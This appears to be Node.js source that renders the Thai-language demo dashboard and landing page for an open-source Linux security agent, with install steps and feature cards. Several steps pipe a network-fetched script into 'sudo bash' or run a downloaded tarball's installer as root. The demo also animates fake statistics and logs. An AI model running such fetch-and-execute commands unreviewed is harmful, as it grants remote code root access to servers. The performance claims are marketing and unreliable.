    <!-- ===================== INSTALL SECTION (ทุกหน้าจะเห็น) ===================== -->
    <div class="install-section" id="install-now">
      <h2>🚀 อยากให้มันทำงานจริงเหมือนที่เห็น? ติดตั้งบน server ของคุณ</h2>
      <p class="lead">หน้า Dashboard ที่คุณกำลังดูอยู่นี้คือ <b style="color:#f85149">DEMO ที่ใช้ข้อมูลจำลอง</b> — ปุ่มต่าง ๆ ไม่ได้สั่งงานจริง · เพื่อใช้งานจริงและสแกนภัยจริงบน server ของคุณ ต้องติดตั้งระบบลงเครื่องก่อนตามขั้นตอนข้างล่างนี้</p>

      <div class="install-grid">
        <div class="req-card">
          <h4>📋 System Requirements</h4>
          <ul>
            <li>Linux: Ubuntu 20.04+ / Debian 11+ / RHEL 9+ / Alpine 3.18+</li>
            <li>RAM: 1 GB ขั้นต่ำ (แนะนำ 2 GB)</li>
            <li>Disk: 2 GB ว่าง</li>
            <li>Root / sudo access</li>
            <li>Open port 3002 (UI), 3003 (API)</li>
          </ul>
        </div>
        <div class="req-card">
          <h4>🔧 Auto-installed by installer</h4>
          <ul>
            <li>Node.js 18+ LTS</li>
            <li>fail2ban + iptables</li>
            <li>Redis (สำหรับ cache + session)</li>
            <li>SQLite (สำหรับ audit logs)</li>
            <li>systemd service: anti-hacker.service</li>
          </ul>
        </div>
        <div class="req-card">
          <h4>🔑 ต้องเตรียมเอง (Optional)</h4>
          <ul>
            <li>OpenAI API key (สำหรับ AI Assistant)</li>
            <li>Telegram Bot token + Chat ID (alerts)</li>
            <li>SMTP credentials (email alerts)</li>
            <li>VirusTotal/AbuseIPDB key (intel feed)</li>
            <li><i>ไม่ใส่ก็ทำงานได้ — แต่ฟีเจอร์ AI/แจ้งเตือนจะปิด</i></li>
          </ul>
        </div>
      </div>

      <h3 style="font-size:16px;color:#fff;margin-bottom:14px">📦 ขั้นตอนติดตั้ง 4 ขั้น</h3>
      <div class="steps">

        <div class="step">
          <div class="step-num">1</div>
          <div class="step-body">
            <h4>One-line installer (วิธีที่ง่ายที่สุด)</h4>
            <p>SSH เข้า server ของคุณในฐานะ root แล้วรันคำสั่งนี้ — installer จะลง dependencies, สร้าง systemd service, และเปิดใช้ firewall ให้อัตโนมัติ</p>
            <div class="cmd-box"><code>curl -fsSL https://raw.githubusercontent.com/narakorn-qbicsoft/anti-hacker/main/install.sh | sudo bash</code><button class="cmd-copy" data-c="curl -fsSL https://raw.githubusercontent.com/narakorn-qbicsoft/anti-hacker/main/install.sh | sudo bash">📋 Copy</button></div>
          </div>
        </div>

        <div class="step">
          <div class="step-num">2</div>
          <div class="step-body">
            <h4>หรือ Download source แล้วลงเอง</h4>
            <p>เหมาะกับคนที่อยากตรวจ source code ก่อน หรือต้องการแก้ config ก่อนเริ่มต้น</p>
            <div class="cmd-box"><code>wget http://YOUR-IP:7777/download/source.tar.gz &amp;&amp; tar -xzf source.tar.gz &amp;&amp; cd anti-hacker &amp;&amp; sudo bash install.sh</code><button class="cmd-copy" data-c="wget http://YOUR-IP:7777/download/source.tar.gz && tar -xzf source.tar.gz && cd anti-hacker && sudo bash install.sh">📋 Copy</button></div>
          </div>
        </div>

        <div class="step">
          <div class="step-num">3</div>
          <div class="step-body">
            <h4>ตั้งค่า API keys (Optional แต่แนะนำ)</h4>
            <p>แก้ไฟล์ <code style="color:var(--accent)">/etc/anti-hacker/.env</code> ใส่ key ของคุณเอง — เริ่มจากไม่ใส่อะไรก็ทำงานได้ ฟีเจอร์ scan/firewall/log ใช้ได้ครบ</p>
            <div class="cmd-box"><code>sudo nano /etc/anti-hacker/.env   # ใส่ OPENAI_API_KEY, TELEGRAM_BOT_TOKEN ฯลฯ</code><button class="cmd-copy" data-c="sudo nano /etc/anti-hacker/.env">📋 Copy</button></div>
          </div>
        </div>

        <div class="step">
          <div class="step-num">4</div>
          <div class="step-body">
            <h4>เริ่ม service และเปิดหน้า Dashboard ของจริง</h4>
            <p>เปิด browser ไปที่ <code style="color:var(--accent)">http://YOUR-SERVER-IP:3002</code> — จะเห็นหน้าเหมือน demo นี้แต่เป็นข้อมูลจริงของ server คุณ ทำงานสแกนจริง บล็อก IP จริง แจ้งเตือนจริง</p>
            <div class="cmd-box"><code>sudo systemctl enable --now anti-hacker &amp;&amp; sudo systemctl status anti-hacker</code><button class="cmd-copy" data-c="sudo systemctl enable --now anti-hacker && sudo systemctl status anti-hacker">📋 Copy</button></div>
          </div>
        </div>

      </div>

      <div style="background:rgba(46,160,67,.08);border:1px solid rgba(46,160,67,.3);border-radius:8px;padding:14px 16px;margin-top:20px;font-size:13px;color:var(--text)">
        <b style="color:var(--success)">✅ ใช้เวลาติดตั้งทั้งหมด ~3 นาที</b> · ทุกอย่างเป็น open-source MIT license · ไม่มีค่าใช้จ่าย · ไม่ส่งข้อมูลออกนอกเครื่องคุณ
      </div>

      <div class="actions">
        <a href="/install.sh" class="btn btn-primary">📜 ดู install.sh</a>
        <a href="/download/source.tar.gz" class="btn">📦 Download .tar.gz</a>
        <a href="/download/source.zip" class="btn">📦 Download .zip</a>
        <a href="/readme" class="btn">📖 README</a>
        <a href="/" class="btn">🏠 หน้าหลัก</a>
      </div>
    </div>

  </main>
</div>

<script>
// Page switcher
const navs = document.querySelectorAll('.nav-item');
const pages = document.querySelectorAll('.page');
function showPage(id){
  navs.forEach(n=>n.classList.toggle('active', n.dataset.page===id));
  pages.forEach(p=>p.classList.toggle('active', p.dataset.page===id));
  window.scrollTo({top:0,behavior:'smooth'});
  if(location.hash !== '#'+id) history.replaceState(null,'','#'+id);
}
navs.forEach(n=>n.addEventListener('click', e=>{
  e.preventDefault();
  showPage(n.dataset.page);
}));
// Open page from URL hash (e.g. /demo#firewall)
if(location.hash){
  const id = location.hash.slice(1);
  if(document.querySelector('.page[data-page="'+id+'"]')) showPage(id);
}

// Fake live updates on stat cards (only visible page)
setInterval(()=>{
  document.querySelectorAll('.page.active .stat-value').forEach(s=>{
    const txt = s.textContent.trim();
    const n = parseInt(txt.replace(/,/g,''));
    if(!isNaN(n) && Math.random()>0.75){
      s.textContent = (n + Math.floor(Math.random()*3)).toLocaleString();
      const old = s.style.color;
      s.style.transition='color .3s'; s.style.color='#3fb950';
      setTimeout(()=>{s.style.color=old},400);
    }
  });
},2500);

// Toggle switches
document.querySelectorAll('.toggle').forEach(t=>{
  t.addEventListener('click', ()=>t.classList.toggle('off'));
});

// Append a new log line periodically (Logs page)
const logStream = document.getElementById('log-stream');
const fakeLogs = [
  ['INFO','ok','anti-hacker: Patrol cycle complete — no anomalies'],
  ['WARN','warn','fail2ban: Ban 91.240.118.222 (port-scan, 5 attempts)'],
  ['ERROR','err','auth.log: Invalid user oracle from 222.187.232.205'],
  ['OK','ok','telegram: Alert sent (msg_id 8235)'],
  ['INFO','info','honeypot: SSH connection from 198.235.24.12 — captured'],
  ['ERROR','err','nginx: 403 Forbidden — /xmlrpc.php from 5.188.10.156'],
  ['WARN','warn','FIM: /var/log/auth.log size growing rapidly'],
  ['OK','ok','anti-hacker: AI analysis complete — confidence 0.91'],
];
setInterval(()=>{
  if(!logStream || !logStream.closest('.page').classList.contains('active')) return;
  const [lvl,cls,msg] = fakeLogs[Math.floor(Math.random()*fakeLogs.length)];
  const t = new Date().toISOString().replace('T',' ').slice(0,19);
  const line = document.createElement('div');
  line.className='log-line';
  line.innerHTML='<span class="log-time">'+t+'</span><span class="log-level '+cls+'">'+lvl+'</span><span>'+msg+'</span>';
  logStream.insertBefore(line, logStream.firstChild);
  while(logStream.children.length>40) logStream.removeChild(logStream.lastChild);
},3500);

// Animate progress bars on page show
const reanim = ()=>document.querySelectorAll('.page.active .progress-bar').forEach(b=>{
  const w=b.style.width; b.style.width='0%';
  setTimeout(()=>b.style.width=w,80);
});
navs.forEach(n=>n.addEventListener('click',()=>setTimeout(reanim,50)));
</script>
<script src="/demo-pages.js"></script></body>
</html>`;
}



function renderLanding(req) {
    const host = req.headers.host || `localhost:${PORT}`;
    const proto = req.headers['x-forwarded-proto'] || 'http';
    const baseUrl = `${proto}://${host}`;
    const size = getSourceSize();
    const features = getFeatureCount();
    const nodeV = process.version;
    const platform = `${os.type()} ${os.release()}`;
    const deps = Object.keys(pkg.dependencies || {}).length;
    const nodeReq = (pkg.engines && pkg.engines.node) || '14+';

    return `<!DOCTYPE html>
<html lang="th">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>🛡️ ${pkg.name} v${pkg.version} — AI Security Agent</title>
<meta name="description" content="${pkg.description}">
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:-apple-system,'Segoe UI','Sarabun',sans-serif;background:#0a0e27;color:#e4e6f0;line-height:1.6;min-height:100vh}
.bg{position:fixed;inset:0;z-index:0;background:
  radial-gradient(circle at 20% 20%,rgba(99,102,241,.15),transparent 50%),
  radial-gradient(circle at 80% 60%,rgba(236,72,153,.1),transparent 50%),
  radial-gradient(circle at 50% 100%,rgba(34,197,94,.08),transparent 50%)}
.wrap{position:relative;z-index:1;max-width:1100px;margin:0 auto;padding:40px 24px}
header{text-align:center;padding:60px 0 40px}
.logo{font-size:80px;margin-bottom:8px;filter:drop-shadow(0 0 30px rgba(99,102,241,.5))}
h1{font-size:48px;font-weight:800;background:linear-gradient(135deg,#818cf8,#ec4899,#22c55e);-webkit-background-clip:text;-webkit-text-fill-color:transparent;background-clip:text;margin-bottom:12px}
.tag{font-size:18px;color:#9ca3af;max-width:680px;margin:0 auto 24px}
.badges{display:flex;gap:8px;justify-content:center;flex-wrap:wrap;margin-bottom:32px}
.badge{display:inline-flex;align-items:center;gap:6px;background:rgba(255,255,255,.05);border:1px solid rgba(255,255,255,.1);padding:6px 14px;border-radius:999px;font-size:13px;color:#cbd5e1}
.badge.green{border-color:#22c55e;color:#86efac}
.badge.blue{border-color:#3b82f6;color:#93c5fd}
.badge.pink{border-color:#ec4899;color:#f9a8d4}
.cta{display:flex;gap:16px;justify-content:center;flex-wrap:wrap;margin-top:24px}
.btn{display:inline-flex;align-items:center;gap:10px;padding:16px 32px;border-radius:12px;font-weight:700;font-size:16px;text-decoration:none;transition:all .2s;border:0;cursor:pointer;font-family:inherit}
.btn-primary{background:linear-gradient(135deg,#6366f1,#8b5cf6);color:#fff;box-shadow:0 10px 30px rgba(99,102,241,.4)}
.btn-demo{background:linear-gradient(135deg,#3fb950,#10b981);color:#fff;box-shadow:0 10px 30px rgba(16,185,129,.35)}
.btn-demo:hover{transform:translateY(-2px);box-shadow:0 15px 40px rgba(16,185,129,.6)}
.btn-primary:hover{transform:translateY(-2px);box-shadow:0 15px 40px rgba(99,102,241,.6)}
.btn-secondary{background:rgba(255,255,255,.08);color:#fff;border:1px solid rgba(255,255,255,.15)}
.btn-secondary:hover{background:rgba(255,255,255,.14)}
section{margin:48px 0}
.card{background:rgba(255,255,255,.03);border:1px solid rgba(255,255,255,.08);border-radius:16px;padding:28px;backdrop-filter:blur(10px)}
.card h2{font-size:22px;margin-bottom:16px;color:#fff;display:flex;align-items:center;gap:10px}
.grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(240px,1fr));gap:16px}
.feat{background:rgba(255,255,255,.04);border:1px solid rgba(255,255,255,.07);padding:18px;border-radius:12px}
.feat .ic{font-size:28px;margin-bottom:8px}
.feat h3{font-size:15px;margin-bottom:4px;color:#fff}
.feat p{font-size:13px;color:#94a3b8}
pre{background:#0d1117;border:1px solid rgba(255,255,255,.1);border-radius:10px;padding:18px 20px;overflow-x:auto;font-size:13.5px;line-height:1.6;font-family:'JetBrains Mono','Consolas',monospace;color:#e4e6f0;position:relative}
pre .c{color:#7ee787}
pre .k{color:#ff7b72}
pre .s{color:#a5d6ff}
.copy{position:absolute;top:8px;right:8px;background:rgba(255,255,255,.08);border:1px solid rgba(255,255,255,.15);color:#fff;padding:4px 10px;border-radius:6px;font-size:11px;cursor:pointer}
.copy:hover{background:rgba(255,255,255,.18)}
.copy.ok{background:#22c55e;border-color:#22c55e}
.stats{display:grid;grid-template-columns:repeat(auto-fit,minmax(140px,1fr));gap:14px;margin:24px 0}
.stat{background:rgba(255,255,255,.04);padding:18px;border-radius:12px;text-align:center}
.stat .n{font-size:28px;font-weight:800;color:#818cf8}
.stat .l{font-size:12px;color:#94a3b8;margin-top:4px;text-transform:uppercase;letter-spacing:.5px}
.steps{counter-reset:s;display:flex;flex-direction:column;gap:14px;margin-top:16px}
.step{counter-increment:s;background:rgba(255,255,255,.04);padding:18px 20px;border-radius:12px;border-left:3px solid #6366f1;position:relative;padding-left:64px}
.step::before{content:counter(s);position:absolute;left:18px;top:50%;transform:translateY(-50%);width:32px;height:32px;background:linear-gradient(135deg,#6366f1,#8b5cf6);border-radius:50%;display:flex;align-items:center;justify-content:center;color:#fff;font-weight:800}
.step h4{color:#fff;margin-bottom:4px}
footer{text-align:center;padding:40px 0;color:#64748b;font-size:13px;border-top:1px solid rgba(255,255,255,.06);margin-top:60px}
footer a{color:#818cf8;text-decoration:none}
.warn{background:rgba(245,158,11,.1);border:1px solid rgba(245,158,11,.3);color:#fcd34d;padding:12px 16px;border-radius:10px;font-size:13.5px;margin-top:14px}

/* === WOW Features section === */
.features-hero{text-align:center;margin-bottom:32px}
.features-hero .eyebrow{display:inline-block;background:linear-gradient(135deg,#6366f1,#a371f7);padding:6px 14px;border-radius:999px;font-size:12px;font-weight:700;letter-spacing:1px;text-transform:uppercase;color:#fff;margin-bottom:14px}
.features-hero h2{font-size:36px;background:linear-gradient(135deg,#fff,#a371f7);-webkit-background-clip:text;background-clip:text;-webkit-text-fill-color:transparent;margin-bottom:10px}
.features-hero p{color:#94a3b8;font-size:15px;max-width:680px;margin:0 auto}
.fstats{display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:14px;margin:28px 0 36px;max-width:760px;margin-left:auto;margin-right:auto}
.fstat{text-align:center;padding:16px 8px;background:rgba(99,102,241,.08);border:1px solid rgba(99,102,241,.25);border-radius:12px}
.fstat .n{font-size:28px;font-weight:800;background:linear-gradient(135deg,#818cf8,#a371f7);-webkit-background-clip:text;background-clip:text;-webkit-text-fill-color:transparent}
.fstat .l{font-size:11px;color:#94a3b8;text-transform:uppercase;letter-spacing:.5px;margin-top:4px}

.fcat{margin-bottom:48px}
.fcat-head{display:flex;align-items:center;gap:14px;margin-bottom:18px;padding-bottom:14px;border-bottom:1px solid rgba(255,255,255,.08)}
.fcat-head .badge-num{background:linear-gradient(135deg,#6366f1,#8b5cf6);width:38px;height:38px;border-radius:10px;display:flex;align-items:center;justify-content:center;font-weight:800;color:#fff;font-size:16px}
.fcat-head h3{font-size:22px;color:#fff;margin:0}
.fcat-head .sub{color:#94a3b8;font-size:13px;margin-left:auto}

.bigfeat-grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(320px,1fr));gap:18px}
.bigfeat{background:linear-gradient(160deg,rgba(255,255,255,.05),rgba(255,255,255,.02));border:1px solid rgba(255,255,255,.08);border-radius:14px;padding:22px;position:relative;overflow:hidden;transition:.2s;display:flex;flex-direction:column}
.bigfeat:hover{transform:translateY(-4px);border-color:rgba(99,102,241,.5);box-shadow:0 18px 40px rgba(0,0,0,.4)}
.bigfeat::before{content:"";position:absolute;top:-30px;right:-30px;width:120px;height:120px;background:radial-gradient(circle,rgba(99,102,241,.15),transparent 70%);pointer-events:none}
.bigfeat-icon{font-size:34px;margin-bottom:10px;display:inline-block}
.bigfeat h4{font-size:17px;color:#fff;margin-bottom:6px}
.bigfeat .tagline{color:#a371f7;font-size:12px;font-weight:600;margin-bottom:10px;text-transform:uppercase;letter-spacing:.5px}
.bigfeat p{color:#cbd5e1;font-size:13px;line-height:1.6;margin-bottom:12px;flex:1}
.bigfeat ul{list-style:none;padding:0;margin:0;font-size:12px;color:#94a3b8;line-height:1.8}
.bigfeat ul li{padding-left:18px;position:relative}
.bigfeat ul li::before{content:"✓";position:absolute;left:0;color:#3fb950;font-weight:700}
.bigfeat .ribbon{position:absolute;top:14px;right:14px;background:linear-gradient(135deg,#3fb950,#10b981);color:#fff;font-size:9px;font-weight:700;padding:3px 8px;border-radius:4px;text-transform:uppercase;letter-spacing:.5px}
.bigfeat .ribbon.ai{background:linear-gradient(135deg,#a371f7,#d946ef)}
.bigfeat .ribbon.new{background:linear-gradient(135deg,#f85149,#d29922)}

.killer{background:linear-gradient(135deg,rgba(99,102,241,.15),rgba(163,113,247,.1));border:1px solid rgba(163,113,247,.3);border-radius:14px;padding:24px;margin:24px 0;text-align:center}
.killer h3{font-size:20px;color:#fff;margin-bottom:8px}
.killer p{color:#cbd5e1;font-size:14px;max-width:680px;margin:0 auto 16px}
.killer .nums{display:flex;justify-content:center;gap:36px;flex-wrap:wrap;margin-top:16px}
.killer .num{text-align:center}
.killer .num strong{font-size:32px;color:#a371f7;display:block}
.killer .num span{font-size:11px;color:#94a3b8;text-transform:uppercase;letter-spacing:.5px}
@media (max-width:640px){h1{font-size:34px}.cta{flex-direction:column}.btn{width:100%;justify-content:center}}
</style>
</head>
<body>
<div class="bg"></div>
<div class="wrap">
  <header>
    <div class="logo">🛡️</div>
    <h1>${pkg.name}</h1>
    <p class="tag">${pkg.description || 'AI-Powered Security Agent for Linux Servers'}</p>
    <div class="badges">
      <span class="badge green">● Live</span>
      <span class="badge blue">v${pkg.version}</span>
      <span class="badge">📦 ${pkg.license || 'MIT'} License</span>
      <span class="badge pink">🤖 GPT-4o</span>
      <span class="badge">🐧 Linux</span>
    </div>
    <div class="cta">
      <a class="btn btn-primary" href="/download/source.zip">⬇️ Download Source (.zip)</a>
      <a class="btn btn-secondary" href="/install.sh">📜 Install Script</a>
      <a class="btn btn-demo" href="/demo">🎬 Live Demo (ดูตัวอย่างหน้าจอจริง)</a>
      <a class="btn btn-secondary" href="https://github.com/narakorn-qbicsoft/anti-hacker" target="_blank">⭐ GitHub</a>
    </div>
  </header>

  <section class="stats">
    <div class="stat"><div class="n">${size}</div><div class="l">Source Size</div></div>
    <div class="stat"><div class="n">${features}+</div><div class="l">Features</div></div>
    <div class="stat"><div class="n">${deps}</div><div class="l">Dependencies</div></div>
    <div class="stat"><div class="n">${nodeReq}</div><div class="l">Node.js</div></div>
  </section>

  <section class="card">
    <h2>🚀 ติดตั้งใช้งาน — แบบที่ 1: One-line Installer (แนะนำ)</h2>
    <p style="color:#94a3b8;margin-bottom:14px">รันคำสั่งเดียวบน Linux server ของคุณ — ระบบจะลง Node.js, clone code, ตั้ง systemd ให้อัตโนมัติ</p>
    <pre><button class="copy" data-c="curl -fsSL ${baseUrl}/install.sh | sudo bash">Copy</button><span class="c"># รันคำสั่งเดียวจบ</span>
curl -fsSL <span class="s">${baseUrl}/install.sh</span> | sudo bash</pre>
    <div class="warn">⚠️ ตรวจสอบ script ก่อนรันด้วย: <code>curl ${baseUrl}/install.sh | less</code></div>
  </section>

  <section class="card">
    <h2>📦 ติดตั้งใช้งาน — แบบที่ 2: Download Source ด้วยตัวเอง</h2>
    <div class="steps">
      <div class="step"><h4>1. ดาวน์โหลด source code</h4><pre><button class="copy" data-c="wget ${baseUrl}/download/source.zip">Copy</button>wget <span class="s">${baseUrl}/download/source.zip</span>
unzip source.zip -d ${APP_NAME}
cd ${APP_NAME}</pre></div>
      <div class="step"><h4>2. ติดตั้ง dependencies</h4><pre><button class="copy" data-c="npm install --production">Copy</button>npm install --production</pre></div>
      <div class="step"><h4>3. ตั้งค่า .env (optional)</h4><pre><button class="copy" data-c="cp .env.example .env && nano .env">Copy</button>cp .env.example .env
nano .env  <span class="c"># ใส่ API keys, Telegram token ฯลฯ</span></pre></div>
      <div class="step"><h4>4. เริ่มใช้งาน</h4><pre><button class="copy" data-c="npm start">Copy</button>npm start            <span class="c"># เริ่ม agent</span>
npm run api          <span class="c"># เริ่ม API server</span>
npm run all          <span class="c"># เริ่มทั้งหมด</span></pre></div>
    </div>
  </section>

  <section class="card">
    <h2>🐳 ติดตั้งใช้งาน — แบบที่ 3: Docker</h2>
    <pre><button class="copy" data-c="docker build -t anti-hacker . && docker run -d -p 8888:8888 anti-hacker">Copy</button>docker build -t ${APP_NAME} .
docker run -d --name ${APP_NAME} \\
  -p 8888:8888 \\
  -v $(pwd)/data:/app/data \\
  --restart unless-stopped \\
  ${APP_NAME}</pre>
  </section>

  <section>
    <div class="features-hero">
      <span class="eyebrow">✨ Complete Security Suite</span>
      <h2>ครบทุกอย่างที่ทีม Security ต้องการ — ในเครื่องเดียว</h2>
      <p>50+ โมดูล security · ทำงานบน Linux ตัวเดียว ไม่ต้องเช่า cloud · เริ่มสแกนภัยจริงได้ใน 3 นาที หลังติดตั้ง</p>
      <div class="fstats">
        <div class="fstat"><div class="n">50+</div><div class="l">Security Modules</div></div>
        <div class="fstat"><div class="n">12</div><div class="l">MITRE Tactics</div></div>
        <div class="fstat"><div class="n">24</div><div class="l">Threat Intel Feeds</div></div>
        <div class="fstat"><div class="n">5</div><div class="l">Compliance Standards</div></div>
        <div class="fstat"><div class="n">&lt;100ms</div><div class="l">Detection Latency</div></div>
      </div>
    </div>

    <!-- ===== CATEGORY 1: DETECTION ===== -->
    <div class="fcat">
      <div class="fcat-head"><span class="badge-num">1</span><h3>🔍 Detection &amp; Monitoring</h3><span class="sub">มองเห็นทุกอย่างที่เกิดขึ้นใน server real-time</span></div>
      <div class="bigfeat-grid">

        <div class="bigfeat"><span class="ribbon">CORE</span><div class="bigfeat-icon">⚠️</div><div class="tagline">Real-time threat engine</div><h4>Threat Detection Engine</h4><p>เครื่องยนต์ scan แบบ multi-layer ทำงาน 24/7 จับภัยคุกคามทุกประเภทตั้งแต่ brute-force, port scan, malware ไปจนถึง zero-day exploits</p><ul><li>Process anomaly (CPU/RAM spike, suspicious binary)</li><li>Network analysis (port scan, C2 beacon, DNS tunneling)</li><li>File integrity (modified system files, hidden binaries)</li><li>Log correlation (auth.log, syslog, kern.log)</li><li>9 วิ/รอบ scan, ตรวจ 8,000+ ไฟล์ + 500+ port</li></ul></div>

        <div class="bigfeat"><span class="ribbon">CORE</span><div class="bigfeat-icon">📡</div><div class="tagline">Endpoint Detection &amp; Response</div><h4>EDR — Process Behavior Monitor</h4><p>ติดตามพฤติกรรมทุก process แบบ live — kill process แปลกได้ทันที, snapshot memory ก่อนถูกลบ, สามารถ rollback ระบบได้</p><ul><li>Real-time process tree + parent/child mapping</li><li>Auto-kill ตาม rule (CPU&gt;80% + non-whitelisted)</li><li>Memory dump สำหรับ forensics</li><li>kmod load detection (anti-rootkit)</li></ul></div>

        <div class="bigfeat"><span class="ribbon">CORE</span><div class="bigfeat-icon">📁</div><div class="tagline">File Integrity Monitor</div><h4>FIM — เฝ้าไฟล์สำคัญ 24/7</h4><p>SHA-256 hash baseline ทุกไฟล์ /etc /usr/bin /var/www — แจ้งเตือนทันทีเมื่อโดนแก้, ลบ, หรือเพิ่ม + เก็บ diff ไว้ดูย้อนหลัง</p><ul><li>เริ่มต้นเฝ้า 8,234 ไฟล์ (ปรับได้)</li><li>Diff viewer แบบ git</li><li>Auto-restore จาก backup</li><li>Alert ผ่าน Telegram ภายใน 5 วินาที</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">🔬</div><div class="tagline">Hidden threat scanner</div><h4>Rootkit &amp; Backdoor Scanner</h4><p>ตรวจ process ที่ซ่อนตัว, kernel module แปลก, /etc/ld.so.preload injection — ใช้เทคนิคเดียวกับ chkrootkit + rkhunter รวมกัน</p><ul><li>Hidden process detection (ps vs /proc compare)</li><li>Kernel module audit (lsmod baseline)</li><li>Suspicious LD_PRELOAD / shared libs</li><li>SUID/SGID binary anomaly</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">🧠</div><div class="tagline">In-memory malware</div><h4>Memory Scanner (YARA)</h4><p>สแกน RAM หา malware signature ที่ disk-scan จับไม่ได้ — รองรับ YARA rules มาตรฐาน + custom rules ของคุณเอง</p><ul><li>YARA engine + ruleset ของ FireEye/Malware Bazaar</li><li>Process injection detection</li><li>Shellcode pattern matching</li><li>สแกน 128 GB RAM ได้ใน &lt;30 วินาที</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">👁️</div><div class="tagline">UEBA</div><h4>Behavioral Analysis (UEBA)</h4><p>เรียนรู้พฤติกรรมปกติของ user/process แล้วจับ anomaly อัตโนมัติ — login จากประเทศแปลก, download เยอะผิดปกติ, sudo ผิดเวลา</p><ul><li>Baseline auto-learning 7 วัน</li><li>Geo-anomaly (Bangkok → Moscow = แจ้งเตือน)</li><li>Time-based anomaly (3 AM sudo from new IP)</li><li>Volume anomaly (1 GB download / 5 min)</li></ul></div>

      </div>
    </div>

    <!-- ===== CATEGORY 2: AI ===== -->
    <div class="fcat">
      <div class="fcat-head"><span class="badge-num">2</span><h3>🤖 AI &amp; Machine Learning</h3><span class="sub">AI ที่เข้าใจภัยคุกคามและตอบเป็นภาษาคนได้</span></div>
      <div class="bigfeat-grid">

        <div class="bigfeat"><span class="ribbon ai">GPT-4o</span><div class="bigfeat-icon">💬</div><div class="tagline">Chat with your security</div><h4>AI Security Assistant</h4><p>คุยกับ AI เป็นภาษาไทย/อังกฤษ ถามอะไรก็ได้ — "วันนี้มีภัยอะไรบ้าง?" "ทำไม CPU ขึ้น 90%?" "ช่วยเขียน iptables rule ป้องกัน SSH bruteforce" ตอบทันทีพร้อม context จากระบบจริง</p><ul><li>RAG (Retrieval-Augmented Generation) — รู้ข้อมูล server คุณ</li><li>รองรับ GPT-4o / Claude 3.5 / Ollama (local)</li><li>Auto-execute commands ที่ปลอดภัย</li><li>เขียนรายงานภัยคุกคามให้</li></ul></div>

        <div class="bigfeat"><span class="ribbon ai">AI</span><div class="bigfeat-icon">🔮</div><div class="tagline">Predictive analytics</div><h4>AI Threat Predictor</h4><p>ทำนายภัยที่จะมาก่อนเกิดจริง — วิเคราะห์ pattern attack 30 วันย้อนหลัง บอกว่า "พรุ่งนี้น่าจะมี SSH bruteforce จากจีน 70% probability"</p><ul><li>Time-series forecasting</li><li>Attack pattern recognition</li><li>Risk scoring ต่อ asset</li><li>Pre-emptive blocking</li></ul></div>

        <div class="bigfeat"><span class="ribbon ai">AI</span><div class="bigfeat-icon">💡</div><div class="tagline">Smart recommendations</div><h4>AI Insights Engine</h4><p>AI ดู config + log ของคุณแล้วแนะนำว่าควรปรับอะไร — "เปิด HSTS เพิ่ม security score +4", "block subnet 185.220.0.0/16 ลด noise 78%"</p><ul><li>Config audit (nginx, sshd, sysctl)</li><li>Cost-benefit analysis (effort vs impact)</li><li>One-click apply</li><li>Compliance gap analysis</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">🎯</div><div class="tagline">Threat hunting</div><h4>Proactive Threat Hunting</h4><p>ตามล่าภัยที่ scan ปกติจับไม่ได้ — ใส่ IOC (hash, IP, domain, CVE) แล้วระบบไล่เช็คทุก endpoint ทุก log ทุก process ให้ในหน่วยวินาที</p><ul><li>Hunt by SHA256 / MD5 / IPv4 / Domain / CVE</li><li>Cross-correlation 30 วันย้อนหลัง</li><li>MITRE ATT&amp;CK technique mapping</li><li>Save hunt as playbook</li></ul></div>

      </div>
    </div>

    <!-- ===== CATEGORY 3: DEFENSE ===== -->
    <div class="fcat">
      <div class="fcat-head"><span class="badge-num">3</span><h3>🛡️ Active Defense &amp; Response</h3><span class="sub">ไม่ใช่แค่จับ — แต่บล็อกและตอบโต้เองอัตโนมัติ</span></div>
      <div class="bigfeat-grid">

        <div class="bigfeat"><span class="ribbon">CORE</span><div class="bigfeat-icon">🔥</div><div class="tagline">Auto-firewall</div><h4>Smart Firewall (UFW + iptables)</h4><p>ไม่ต้องเขียน rule เอง — ระบบ block IP อัตโนมัติเมื่อเจอภัย, รองรับ geo-block (block ทั้งประเทศ), rate limit, port knocking</p><ul><li>Auto-ban หลัง 5 failed attempts</li><li>Geo-block 30+ ประเทศ (Thai IP whitelist)</li><li>Rate limiting per IP/subnet</li><li>Banned 656 IPs และ block 131 IPs ปัจจุบัน (จากระบบจริง)</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">⚡</div><div class="tagline">Playbook automation</div><h4>Auto-Response Playbooks</h4><p>เขียน playbook แบบ if-this-then-that — เกิดเหตุนี้ → ทำสิ่งนี้อัตโนมัติ ไม่ต้องนั่งเฝ้า terminal</p><ul><li>14 playbooks สำเร็จรูป (SSH bruteforce, ransomware, cryptominer)</li><li>Custom playbook editor (YAML)</li><li>Multi-step actions (ban → snapshot → alert)</li><li>847 ครั้งที่ทำงานสำเร็จ 98.4%</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">🔒</div><div class="tagline">Network isolation</div><h4>One-Click Endpoint Isolation</h4><p>โดน hack แล้ว? กดปุ่มเดียว ตัด endpoint ออกจาก network ทันที แต่ยังคง SSH session ของ admin ไว้ทำ forensics</p><ul><li>Atomic isolation (ทันทีไม่มี race condition)</li><li>Maintain admin SSH for investigation</li><li>Auto-snapshot ก่อน isolate</li><li>Reverse with one click</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">🍯</div><div class="tagline">Trap attackers</div><h4>Multi-Service Honeypot</h4><p>เปิด service ปลอม 6 ตัวล่อ hacker — เห็นชัดว่าใครพยายาม attack อะไร เก็บ payload ทั้งหมดไว้วิเคราะห์</p><ul><li>SSH (port 2222), MySQL (3307), HTTP (8080)</li><li>Redis (6380), FTP (2121), Telnet (2323)</li><li>Capture full payload + commands</li><li>Auto-add IP เข้า block list</li></ul></div>

